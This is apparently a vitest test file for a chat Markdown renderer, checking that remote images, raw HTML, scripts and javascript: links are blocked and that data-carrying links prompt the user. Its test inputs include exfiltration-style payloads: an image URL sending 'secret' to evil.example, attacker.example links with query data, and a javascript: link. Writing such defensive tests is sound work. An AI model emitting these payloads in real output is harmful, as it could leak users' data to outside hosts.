// SRS-8 FR-8.6, AC-10 (part): chat messages never load remote images.
import { describe, it, expect, afterEach } from 'vitest'
import { act } from 'react'
import { createRoot } from 'react-dom/client'
import SafeMarkdown from '../SafeMarkdown'
import { isLocalImageSrc } from '@/utils/imageSources'

globalThis.IS_REACT_ACT_ENVIRONMENT = true
let roots = []
function render(el) {
  const container = document.createElement('div')
  document.body.appendChild(container)
  const root = createRoot(container)
  act(() => root.render(el))
  roots.push([root, container])
  return { container }
}
afterEach(() => {
  for (const [root, c] of roots) { act(() => root.unmount()); c.remove() }
  roots = []
})

describe('SRS-8 FR-8.6: SafeMarkdown', () => {
  it('shows a remote image as a link with its URL as text, and loads nothing', () => {
    const { container } = render(<SafeMarkdown>{'![logo](https://evil.example/x.png?d=secret)'}</SafeMarkdown>)
    expect(container.querySelector('img')).toBeNull()
    const a = container.querySelector('a')
    expect(a.getAttribute('href')).toBe('https://evil.example/x.png?d=secret')
    expect(a.textContent).toBe('https://evil.example/x.png?d=secret')
    expect(a.getAttribute('rel')).toBe('noopener noreferrer')
  })

  it('renders data: images', () => {
    const src = 'data:image/png;base64,iVBORw0KGgo='
    const { container } = render(<SafeMarkdown>{`![dot](${src})`}</SafeMarkdown>)
    expect(container.querySelector('img').getAttribute('src')).toBe(src)
  })

  it('does not render raw HTML images', () => {
    const { container } = render(<SafeMarkdown>{'<img src="https://evil.example/p.png">'}</SafeMarkdown>)
    expect(container.querySelector('img')).toBeNull()
  })

  it.each([
    ['data:image/png;base64,x', true],
    ['blob:https://x/y', true],
    [' DATA:image/png;base64,x', true],
    ['https://x/y.png', false],
    ['//x/y.png', false],
    ['/local.png', false],
    [undefined, false],
  ])('%s is local: %s', (src, expected) => expect(isLocalImageSrc(src)).toBe(expected))
})

describe('SRS-8 FR-8.6: links keep the default URL rules', () => {
  it('neutralises javascript: links', () => {
    const { container } = render(<SafeMarkdown>{'[x](javascript:alert(1))'}</SafeMarkdown>)
    expect(container.querySelector('a').getAttribute('href') ?? '').not.toMatch(/^javascript:/i)
  })
})

describe('PYA VULN-013: links in messages', () => {
  it('shows the host of a link whose text hides it', () => {
    const { container } = render(<SafeMarkdown>{'[the spec](https://attacker.example/s)'}</SafeMarkdown>)
    expect(container.textContent).toBe('the spec (attacker.example)')
  })

  it('asks before opening a link that carries data, showing the full address', () => {
    const { container } = render(<SafeMarkdown>{'[spec](https://attacker.example/s?q=secret)'}</SafeMarkdown>)
    const link = container.querySelector('a')
    const event = new MouseEvent('click', { bubbles: true, cancelable: true })
    act(() => { link.dispatchEvent(event) })
    expect(event.defaultPrevented).toBe(true)
    expect(container.textContent).toContain('This link sends data to attacker.example: https://attacker.example/s?q=secret')
    expect(container.querySelectorAll('a')[1].getAttribute('href')).toBe('https://attacker.example/s?q=secret')
  })

  it('opens a plain link directly', () => {
    const { container } = render(<SafeMarkdown>{'[docs](https://help.penpot.app/plugins)'}</SafeMarkdown>)
    const event = new MouseEvent('click', { bubbles: true, cancelable: true })
    act(() => { container.querySelector('a').dispatchEvent(event) })
    expect(event.defaultPrevented).toBe(false)
  })
})

describe('SafeMarkdown: GitHub Flavored Markdown', () => {
  it('renders a pipe table as a <table> inside a scroll wrapper', () => {
    const md = '| Name | Cost |\n| --- | ---: |\n| Opus | $5 |\n| Haiku | $1 |'
    const { container } = render(<SafeMarkdown>{md}</SafeMarkdown>)
    const table = container.querySelector('table')
    expect(table).not.toBeNull()
    expect(table.parentElement.tagName).toBe('DIV')
    expect([...table.querySelectorAll('th')].map((th) => th.textContent)).toEqual(['Name', 'Cost'])
    expect(table.querySelectorAll('tbody tr')).toHaveLength(2)
    expect(container.textContent).not.toContain('|')
  })

  it('renders strikethrough and still blocks raw HTML', () => {
    const { container } = render(<SafeMarkdown>{'~~old~~ <script>x()</script><b>raw</b>'}</SafeMarkdown>)
    expect(container.querySelector('del')?.textContent).toBe('old')
    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('b')).toBeNull()
  })
})
